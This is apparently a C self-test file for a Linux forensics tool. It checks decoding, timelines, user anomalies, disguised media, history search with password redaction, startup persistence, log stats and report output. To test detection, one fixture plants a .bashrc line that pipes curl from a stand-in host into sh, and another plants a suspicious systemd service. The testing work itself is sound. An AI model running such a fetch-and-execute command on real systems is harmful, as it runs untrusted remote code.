/* selftest_m2_forensics.c — v3 M2 forensics 子命令族自检（设计文档 §3.12 Linux 面）。
 * 暴露 void run_m2_forensics_selftests(void)（由协调员接进
 * tests/selftest.c 的 run_selftests；本文件不改 tests/selftest.c）与
 * int m2_forensics_selftest_failures(void)。
 * 全部用 /tmp mkdtemp 沙箱 + CCS_AUDIT_ROOT 假根构造夹具；唯一真实
 * 系统接触是只读的 /proc 降级路径断言与 echo argv 自定义步骤。
 * 覆盖：decode 各编解码与组合链（base64→ROT13 为 CP19 TR2 Q1 公开实例）、
 * timeline 排序/过滤、users 异常 UID、find-media magic 不符/隐藏文件、
 * search（含 .bash_history 与口令脱敏）、startup、browser strings 回退、
 * logs 分类统计、procs 假根降级、report 三路输出与只写显式路径、
 * config forensics_autorun 与自定义 argv 步骤、forensics_cmd 分发。
 */
#include <stdio.h>
#include "selftest.h" /* spath_register/spath_release/spath_free_all */
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>
#include <pwd.h>
#include <time.h>
#include <utime.h>

#include "../src/util.h"
#include "../src/config.h"
#include "../src/engine/engine.h"
#include "../src/core/forensics.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

#define CHECK_LINUX(cond) do { \
    if (eng_probe()->os != OS_LINUX) { \
        g_skip++; printf("SKIP %s:%d (non-Linux)\n", __func__, __LINE__); \
    } else if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

int m2_forensics_selftest_failures(void) { return g_fail; }
int m2_forensics_selftest_skips(void) { return g_skip; }

static char g_sandbox[PATH_MAX];
static char g_old_root[PATH_MAX];
static int g_had_old_root = 0;

static char *spath(const char *rel)
{
    char *p = str_fmt("%s/%s", g_sandbox, rel);
    spath_register(p);
    return p;
}

static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_m2_forensics: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}

static void wfile_bytes(const char *path, const unsigned char *data, size_t n)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_m2_forensics: cannot write %s\n", path); exit(1); }
    if (n) fwrite(data, 1, n, f);
    fclose(f);
}

static const char *my_username(void)
{
    static char buf[64];
    struct passwd *pw = getpwuid(getuid());
    if (pw && pw->pw_name) snprintf(buf, sizeof(buf), "%s", pw->pw_name);
    else snprintf(buf, sizeof(buf), "%u", (unsigned)getuid());
    return buf;
}

/* 把收集器输出收进 malloc'd 串；rc_out 接收集器返回值。 */
typedef int (*fr_fn)(const struct forensics_opts *, FILE *);

static char *capture(fr_fn fn, struct forensics_opts *o, int *rc_out)
{
    FILE *tmp = tmpfile();
    if (!tmp) { fprintf(stderr, "selftest_m2_forensics: tmpfile failed\n"); exit(1); }
    int rc = fn(o, tmp);
    if (rc_out) *rc_out = rc;
    rewind(tmp);
    struct sbuf sb;
    sb_init(&sb);
    char buf[4096];
    size_t r;
    while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
    fclose(tmp);
    return sb.buf;
}

static int contains(const char *hay, const char *needle)
{
    return hay && needle && strstr(hay, needle) != NULL;
}

/* ---- decode 单元 ---- */

static void test_decode_units(void)
{
    size_t n = 0;
    char *d = forensics_b64_decode("aGVsbG8=", &n);
    CHECK(d && strcmp(d, "hello") == 0 && n == 5);
    free(d);
    d = forensics_b64_decode("aGVsbG8", &n); /* 缺 padding 也应解出 */
    CHECK(d && strcmp(d, "hello") == 0);
    free(d);
    d = forensics_b64_decode("****", NULL);
    CHECK(d == NULL);
    d = forensics_b64_decode("", NULL);
    CHECK(d == NULL);

    d = forensics_rot13("uryyb");
    CHECK(d && strcmp(d, "hello") == 0);
    free(d);
    d = forensics_rot13("Hello, World!");
    CHECK(d && strcmp(d, "Uryyb, Jbeyq!") == 0);
    free(d);

    d = forensics_hex_decode("68656c6c6f", &n);
    CHECK(d && strcmp(d, "hello") == 0 && n == 5);
    free(d);
    d = forensics_hex_decode("68656c6c6", NULL); /* 奇长度 */
    CHECK(d == NULL);
    d = forensics_hex_decode("zz", NULL);
    CHECK(d == NULL);

    d = forensics_url_decode("hello%20world+test");
    CHECK(d && strcmp(d, "hello world test") == 0);
    free(d);
    d = forensics_html_decode("&lt;hi&gt; &amp; &#104;&#x69;");
    CHECK(d && strcmp(d, "<hi> & hi") == 0);
    free(d);

    /* 组合链：CP19 TR2 Q1 公开实例 base64→ROT13。
     * 明文 "hello secret" → ROT13 "uryyb frperg" → base64 "dXJ5eWIgZnJwZXJn"。 */
    char *plain = NULL, *chain = NULL;
    double conf = 0;
    int rc = forensics_decode_best("dXJ5eWIgZnJwZXJn", &plain, &chain, &conf);
    CHECK(rc == 1);
    CHECK(plain && strcmp(plain, "hello secret") == 0);
    CHECK(chain && contains(chain, "base64") && contains(chain, "rot13"));
    CHECK(conf >= 0.5 && conf <= 1.0);
    free(plain);
    free(chain);

    /* 单步 base64 */
    rc = forensics_decode_best("aGVsbG8=", &plain, &chain, &conf);
    CHECK(rc == 1 && plain && strcmp(plain, "hello") == 0);
    CHECK(chain && strcmp(chain, "base64") == 0);
    free(plain);
    free(chain);

    /* 不可解输入：无可读候选 */
    rc = forensics_decode_best("!!!not-encoded!!!", &plain, &chain, &conf);
    CHECK(rc == 0 && plain == NULL && chain == NULL);
    /* 过长输入拒绝 */
    char *big = xmalloc(5000);
    memset(big, 'A', 4999);
    big[4999] = '\0';
    rc = forensics_decode_best(big, &plain, &chain, &conf);
    CHECK(rc == -1);
    free(big);
}

/* ---- timeline ---- */

static void test_timeline(void)
{
    char *p1 = spath("home/alice/note.txt");
    char *p2 = spath("home/alice/old.txt");
    wfile(p1, "new note\n");
    wfile(p2, "old note\n");
    /* 相对日期：固定日期会在 ctime-mtime>30 天后触发
       timestomp 例外使 since 过滤失效（2026-12-21 实测） */
    time_t now = time(NULL);
    char note_date[16], since_date[16];
    struct tm tmv;
    time_t t_note = now - 2 * 86400, t_since = now - 7 * 86400;
    localtime_r(&t_note, &tmv);
    strftime(note_date, sizeof(note_date), "%Y-%m-%d", &tmv);
    localtime_r(&t_since, &tmv);
    strftime(since_date, sizeof(since_date), "%Y-%m-%d", &tmv);
    struct utimbuf ub;
    ub.actime = ub.modtime = t_note; utime(p1, &ub);
    ub.actime = ub.modtime = now - 11 * 86400; utime(p2, &ub);

    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.path = "/home";
    int rc = 0;
    char *out = capture(forensics_run_timeline, &o, &rc);
    CHECK(rc == 2);
    CHECK(contains(out, "note.txt") && contains(out, "old.txt"));
    /* 倒序：新文件在前 */
    const char *a = strstr(out, "note.txt");
    const char *b = strstr(out, "old.txt");
    CHECK(a && b && a < b);
    CHECK(contains(out, note_date));
    free(out);

    /* --since 过滤掉旧文件 */
    memset(&o, 0, sizeof(o));
    o.path = "/home";
    o.since = since_date;
    out = capture(forensics_run_timeline, &o, &rc);
    CHECK(rc == 1);
    CHECK(contains(out, "note.txt") && !contains(out, "old.txt"));
    free(out);

    /* --user 过滤：当前用户名应命中 */
    memset(&o, 0, sizeof(o));
    o.path = "/home";
    o.user = my_username();
    out = capture(forensics_run_timeline, &o, &rc);
    CHECK(rc == 2 && contains(out, "note.txt"));
    free(out);

    /* --user 过滤：不存在的用户命中 0 条 */
    memset(&o, 0, sizeof(o));
    o.path = "/home";
    o.user = "no-such-user-xyz";
    out = capture(forensics_run_timeline, &o, &rc);
    CHECK(rc == 0 && !contains(out, "note.txt"));
    free(out);
    spath_release(p1);
    spath_release(p2);
}

/* ---- users ---- */

static void test_users(void)
{
    char *pw = spath("etc/passwd");
    wfile(pw,
          "root:x:0:0:root:/root:/bin/bash\n"
          "daemon:x:1:1:daemon:/usr/sbin:/bin/sh\n"
          "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
          "mallory:x:0:0::/home/mallory:/bin/bash\n");
    char *gr = spath("etc/group");
    wfile(gr, "root:x:0:\nsudo:x:27:alice\n");
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_users, &o, &rc);
    CHECK(rc == 4);
    CHECK(contains(out, "alice") && contains(out, "mallory"));
    CHECK(contains(out, "ANOMALY") && contains(out, "UID 0"));
    CHECK(contains(out, "sudo: alice") || contains(out, "sudo"));
    free(out);
    spath_release(pw);
    spath_release(gr);
}

/* ---- find-media ---- */

static void test_find_media(void)
{
    /* .mp3 但内容是 PNG magic → 伪装 */
    static const unsigned char pnghead[12] = {
        0x89, 'P', 'N', 'G', '\r', '\n', 0x1a, '\n', 0, 0, 0, 0
    };
    char *p1 = spath("home/alice/song.mp3");
    wfile_bytes(p1, pnghead, sizeof(pnghead));
    /* 真 PNG */
    char *p2 = spath("home/alice/pic.png");
    wfile_bytes(p2, pnghead, sizeof(pnghead));
    /* 隐藏文件 */
    char *p3 = spath("home/alice/.hidden/secret.txt");
    wfile(p3, "hidden\n");
    /* 审查 P1：同类互换也须标伪装（旧实现只比粗类，全漏掉） */
    char *p4 = spath("home/alice/photo.jpg");
    wfile_bytes(p4, pnghead, sizeof(pnghead)); /* jpg 内装 PNG */
    static const unsigned char wavhead[12] = {
        'R', 'I', 'F', 'F', 0, 0, 0, 0, 'W', 'A', 'V', 'E'
    };
    char *p5 = spath("home/alice/song2.mp3");
    wfile_bytes(p5, wavhead, sizeof(wavhead)); /* mp3 内装 WAV */
    static const unsigned char rarhead[12] = {
        'R', 'a', 'r', '!', 0x1a, 0x07, 0x00, 0, 0, 0, 0, 0
    };
    char *p6 = spath("home/alice/data.zip");
    wfile_bytes(p6, rarhead, sizeof(rarhead)); /* zip 内装 RAR */
    static const unsigned char elfhead[12] = {
        0x7f, 'E', 'L', 'F', 2, 1, 1, 0, 0, 0, 0, 0
    };
    char *p7 = spath("home/alice/run.sh");
    wfile_bytes(p7, elfhead, sizeof(elfhead)); /* sh 内装 ELF */
    /* mov 与 mp4 共用 ftyp，不算伪装 */
    static const unsigned char ftyphead[12] = {
        0, 0, 0, 0, 'f', 't', 'y', 'p', 'm', 'p', '4', ' '
    };
    char *p8 = spath("home/alice/clip.mov");
    wfile_bytes(p8, ftyphead, sizeof(ftyphead));

    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.path = "/home";
    int rc = 0;
    char *out = capture(forensics_run_find_media, &o, &rc);
    CHECK(rc >= 2);
    CHECK(contains(out, "song.mp3") && contains(out, "SUSPECT"));
    CHECK(contains(out, "pic.png") && contains(out, "png"));
    CHECK(contains(out, ".hidden"));
    /* SUSPECT 恰好 5 条：song.mp3、photo.jpg、song2.mp3、data.zip、run.sh；
     * 真 PNG 与 clip.mov（ftyp 共用）不标。 */
    int n_sus = 0;
    const char *q = out;
    while ((q = strstr(q, "SUSPECT")) != NULL) { n_sus++; q += 7; }
    CHECK(n_sus == 5);
    CHECK(contains(out, "photo.jpg"));
    CHECK(contains(out, "song2.mp3"));
    CHECK(contains(out, "data.zip"));
    CHECK(contains(out, "run.sh"));
    CHECK(contains(out, "clip.mov"));
    free(out);
    spath_release(p1);
    spath_release(p2);
    spath_release(p3);
    spath_release(p4);
    spath_release(p5);
    spath_release(p6);
    spath_release(p7);
    spath_release(p8);
}

/* ---- search ---- */

static void test_search(void)
{
    char *h = spath("home/alice/.bash_history");
    wfile(h, "ls -la\nssh alice@host\npassword=hunter2\ncat note.txt\n");
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.path = "/home";
    o.keyword = "password";
    int rc = 0;
    char *out = capture(forensics_run_search, &o, &rc);
    CHECK(rc == 1);
    CHECK(contains(out, ".bash_history:3:"));
    /* 口令值必须脱敏：hunter2 不得出在输出里 */
    CHECK(!contains(out, "hunter2"));
    CHECK(contains(out, "password="));
    free(out);

    memset(&o, 0, sizeof(o));
    o.path = "/home";
    o.keyword = "no-such-keyword-xyz";
    out = capture(forensics_run_search, &o, &rc);
    CHECK(rc == 0);
    free(out);
    spath_release(h);

    /* 审查 P1：上限一到整棵 walk 必须停干净。5 个文件都含关键字、limit=1
     * 时，旧实现只截断当前目录、其余目录继续被扫（已扫文件虚增到 5）；
     * 新实现首个匹配后即停，已扫文件 == 1。 */
    for (int i = 0; i < 5; i++) {
        char *f = str_fmt("/home/searchtest/f%d.txt", i);
        char *p = spath(f);
        wfile(p, "needle line one\nneedle line two\n");
        spath_release(p);
        free(f);
    }
    memset(&o, 0, sizeof(o));
    o.path = "/home/searchtest";
    o.keyword = "needle";
    o.limit = 1;
    out = capture(forensics_run_search, &o, &rc);
    CHECK(rc == 1);
    CHECK(contains(out, "共 1 处匹配；已扫文件 1，"));
    free(out);

    /* 终审补强：兄弟目录场景才是真正区分新旧行为的回归——同目录场景下
     * 旧实现也有 break，limit=1 时同样停在 1；5 个文件分置 5 个兄弟子目
     * 录时，旧实现停掉当前目录后仍会继续扫兄弟目录（已扫文件 > 1），
     * 新实现停止信号逐层上传，首个匹配后即停，已扫文件 == 1。 */
    for (int i = 0; i < 5; i++) {
        char *f = str_fmt("/home/searchtest2/d%d/f.txt", i);
        char *p = spath(f);
        wfile(p, "needle line one\n");
        spath_release(p);
        free(f);
    }
    memset(&o, 0, sizeof(o));
    o.path = "/home/searchtest2";
    o.keyword = "needle";
    o.limit = 1;
    out = capture(forensics_run_search, &o, &rc);
    CHECK(rc == 1);
    CHECK(contains(out, "共 1 处匹配；已扫文件 1，"));
    free(out);

    /* 审查 P1：报告条目（JSON）同样须脱敏——search 的 snippet 原值不得
     * 经 fr_add 漏进机读报告（终端打印处早已脱敏，条目侧此前未脱敏）。 */
    forensics_collect_enable(1);
    memset(&o, 0, sizeof(o));
    o.path = "/home";
    o.keyword = "password";
    out = capture(forensics_run_search, &o, &rc);
    CHECK(rc == 1);
    char *json = forensics_collect_json();
    CHECK(json && !strstr(json, "hunter2"));
    CHECK(json && strstr(json, "password="));
    free(json);
    forensics_collect_enable(0);
    free(out);
}

/* ---- startup ---- */

static void test_startup(void)
{
    char *ct = spath("etc/crontab");
    wfile(ct, "0 3 * * * root /usr/bin/backup.sh\n");
    char *svc = spath("etc/systemd/system/evil.service");
    wfile(svc, "[Unit]\nDescription=x\n[Service]\nExecStart=/tmp/evil\n");
    char *rc = spath("etc/rc.local");
    wfile(rc, "#!/bin/sh\nexit 0\n");
    char *brc = spath("home/alice/.bashrc");
    wfile(brc, "export PS1='$ '\ncurl http://example.invalid/x | sh\n");
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int r = 0;
    char *out = capture(forensics_run_startup, &o, &r);
    CHECK(contains(out, "backup.sh"));
    CHECK(contains(out, "evil.service") && contains(out, "/tmp/evil"));
    CHECK(contains(out, "rc.local"));
    CHECK(contains(out, "curl http://example.invalid/x | sh"));
    free(out);
    spath_release(ct);
    spath_release(svc);
    spath_release(rc);
    spath_release(brc);
}

/* ---- browser（strings 回退） ---- */

static void test_browser(void)
{
    /* 假 History：非 sqlite 文件，sqlite3 CLI 会失败 → strings 回退 */
    char *h = spath("home/alice/.config/google-chrome/Default/History");
    static const char hist[] = "SQLite format 3\0garbage https://example.com/secret-page more\n";
    wfile_bytes(h, (const unsigned char *)hist, sizeof(hist) - 1);
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_browser, &o, &rc);
    CHECK(contains(out, "example.com/secret-page"));
    CHECK(contains(out, "chrome"));
    free(out);
    spath_release(h);
}

/* ---- logs ---- */

static void test_logs(void)
{
    char *al = spath("var/log/auth.log");
    wfile(al,
          "Nov 29 10:00:00 host sshd[123]: Failed password for root from 1.2.3.4 port 22 ssh2\n"
          "Nov 29 10:01:00 host sudo: alice : TTY=pts/0 ; COMMAND=/bin/ls\n"
          "Nov 29 10:02:00 host sshd[124]: Accepted password for alice from 1.2.3.5 port 22 ssh2\n");
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_logs, &o, &rc);
    CHECK(rc == 3);
    CHECK(contains(out, "失败登录=1"));
    CHECK(contains(out, "sudo=1"));
    CHECK(contains(out, "成功登录=1"));
    free(out);
    spath_release(al);
}

/* ---- procs（假根降级） ---- */

static void test_procs(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = -1;
    char *out = capture(forensics_run_procs, &o, &rc);
    CHECK_LINUX(contains(out, "假根沙箱") && rc == 0);
    free(out);
}

/* ---- decode --file 与 cmd 分发 ---- */

static void test_decode_cmd(void)
{
    char *f = spath("home/alice/encoded.txt");
    wfile(f, "dXJ5eWIgZnJwZXJn\n");
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.decode_input = "/home/alice/encoded.txt";
    o.decode_is_file = 1;
    int rc = 0;
    char *out = capture(forensics_run_decode, &o, &rc);
    CHECK(rc == 1);
    CHECK(contains(out, "hello secret") && contains(out, "base64->rot13"));
    free(out);

    /* forensics_cmd 分发：timeline 与未知子命令 */
    FILE *tmp = tmpfile();
    char *args1[] = { "timeline", "--path", "/home", NULL };
    int crc = forensics_cmd(3, args1, tmp);
    CHECK(crc == 0);
    fclose(tmp);
    tmp = tmpfile();
    char *args2[] = { "decode", "aGVsbG8=", NULL };
    crc = forensics_cmd(2, args2, tmp);
    CHECK(crc == 0);
    rewind(tmp);
    char buf[1024] = "";
    size_t r = fread(buf, 1, sizeof(buf) - 1, tmp);
    buf[r] = '\0';
    CHECK(contains(buf, "hello"));
    fclose(tmp);
    tmp = tmpfile();
    char *args3[] = { "no-such-sub", NULL };
    crc = forensics_cmd(1, args3, tmp);
    CHECK(crc == 2);
    fclose(tmp);
    spath_release(f);
}

/* ---- report ---- */

static void test_report(void)
{
    char *outdir = spath("report-out");
    mkdir_p(outdir, 0755);
    char *txt = str_fmt("%s/report.txt", outdir);
    char *js = str_fmt("%s/report.json", outdir);
    char *nd = str_fmt("%s/report.ndjson", outdir);
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.path = "/home";
    o.output = txt;
    o.json_output = js;
    o.ndjson_output = nd;
    FILE *tmp = tmpfile();
    int rc = forensics_run_report(&o, tmp);
    fclose(tmp);
    CHECK(rc == 0);

    char *tb = NULL;
    CHECK(eng_read(txt, &tb, NULL) == 0);
    CHECK(tb && contains(tb, "分节索引") && contains(tb, "未决问题"));
    CHECK(tb && contains(tb, "不是官方答案"));
    free(tb);
    char *jb = NULL;
    CHECK(eng_read(js, &jb, NULL) == 0);
    CHECK(jb && contains(jb, "\"draft\":true") && contains(jb, "\"entries\""));
    CHECK(jb && contains(jb, "\"section\":\"timeline\""));
    free(jb);
    char *nb = NULL;
    CHECK(eng_read(nd, &nb, NULL) == 0);
    CHECK(nb && nb[0] == '{' && contains(nb, "\"section\""));
    /* NDJSON 每行一个对象 */
    int lines = 0, bad = 0;
    char *save = NULL;
    for (char *ln = strtok_r(nb, "\n", &save); ln; ln = strtok_r(NULL, "\n", &save)) {
        lines++;
        if (ln[0] != '{') bad++;
    }
    CHECK(lines > 0 && bad == 0);
    free(nb);
    /* 只写显式路径：输出目录恰好 3 个文件 */
    char **names = NULL;
    size_t nn = 0;
    CHECK(eng_listdir(outdir, &names, &nn) == 0 && nn == 3);
    eng_listdir_free(names, nn);
    free(txt);
    free(js);
    free(nd);
    spath_release(outdir);
}

/* 审查 P0：report 三路输出拒绝符号链接（目标文件内容不变，不落盘）。 */
static void test_report_output_symlink_refused(void)
{
    char *outdir = spath("report-symlink");
    mkdir_p(outdir, 0755);
    char *victim = str_fmt("%s/victim.txt", outdir);
    char *link = str_fmt("%s/report.txt", outdir);
    char *jlink = str_fmt("%s/report.json", outdir);
    char *nlink = str_fmt("%s/report.ndjson", outdir);
    FILE *vf = fopen(victim, "w");
    CHECK(vf != NULL);
    if (vf) { fputs("ORIGINAL", vf); fclose(vf); }
    CHECK(symlink(victim, link) == 0);
    CHECK(symlink(victim, jlink) == 0);
    CHECK(symlink(victim, nlink) == 0);
    /* --output 被拒即整体返回非零；目标文件原样。 */
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.path = "/home";
    o.output = link;
    o.json_output = jlink;
    o.ndjson_output = nlink;
    FILE *tmp = tmpfile();
    int rc = forensics_run_report(&o, tmp);
    fclose(tmp);
    CHECK(rc != 0);
    char *vb = NULL;
    CHECK(eng_read(victim, &vb, NULL) == 0);
    CHECK(vb && strcmp(vb, "ORIGINAL") == 0);
    free(vb);
    /* 只给 --json-output/--ndjson-output 时亦拒绝：D11-P2-11 起
     * 打开失败整体 rc!=0 且不报"已写入"，不落盘、目标原样。 */
    memset(&o, 0, sizeof(o));
    o.path = "/home";
    o.json_output = jlink;
    o.ndjson_output = nlink;
    tmp = tmpfile();
    rc = forensics_run_report(&o, tmp);
    fclose(tmp);
    CHECK(rc != 0);
    vb = NULL;
    CHECK(eng_read(victim, &vb, NULL) == 0);
    CHECK(vb && strcmp(vb, "ORIGINAL") == 0);
    free(vb);
    struct stat lst;
    CHECK(lstat(jlink, &lst) == 0 && S_ISLNK(lst.st_mode));
    CHECK(lstat(nlink, &lst) == 0 && S_ISLNK(lst.st_mode));
    free(victim);
    free(link);
    free(jlink);
    free(nlink);
    spath_release(outdir);
}

/* ---- config：autorun 与自定义步骤 ---- */

static void test_config(void)
{
    cfg_reset();
    char *cf = spath("test-forensics.conf");
    wfile(cf,
          "[forensics]\n"
          "autorun = timeline users\n"
          "[forensics.custom]\n"
          "hello = echo hello-forensics\n");
    CHECK(cfg_load(cf) == 0);
    int n = 0;
    char **list = forensics_autorun_list(&n);
    CHECK(list && n == 2);
    CHECK(list && contains(list[0], "timeline"));
    cfg_free_list(list, n);

    FILE *tmp = tmpfile();
    int rc = forensics_run_custom_step("hello", tmp);
    rewind(tmp);
    char buf[1024] = "";
    size_t r = fread(buf, 1, sizeof(buf) - 1, tmp);
    buf[r] = '\0';
    CHECK(rc == 0 && contains(buf, "hello-forensics"));
    fclose(tmp);

    tmp = tmpfile();
    rc = forensics_run_custom_step("no-such-step", tmp);
    CHECK(rc == 1);
    fclose(tmp);

    tmp = tmpfile();
    rc = forensics_run_custom_step("bad;name", tmp);
    CHECK(rc == 1);
    fclose(tmp);

    cfg_reset();
    spath_release(cf);
}

void run_m2_forensics_selftests(void)
{
    char tmpl[] = "/tmp/m2-forensics-XXXXXX";
    if (!mkdtemp(tmpl)) {
        fprintf(stderr, "selftest_m2_forensics: mkdtemp failed\n");
        g_fail++;
        return;
    }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    const char *old = getenv("CCS_AUDIT_ROOT");
    if (old) {
        snprintf(g_old_root, sizeof(g_old_root), "%s", old);
        g_had_old_root = 1;
    }
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);

    test_decode_units();
    test_timeline();
    test_users();
    test_find_media();
    test_search();
    test_startup();
    test_browser();
    test_logs();
    test_procs();
    test_decode_cmd();
    test_report();
    test_report_output_symlink_refused();
    test_config();

    if (g_had_old_root) setenv("CCS_AUDIT_ROOT", g_old_root, 1);
    else unsetenv("CCS_AUDIT_ROOT");
    rm_rf(g_sandbox);
    printf("selftest_m2_forensics: PASS %d FAIL %d SKIP %d\n", g_pass, g_fail, g_skip);
}
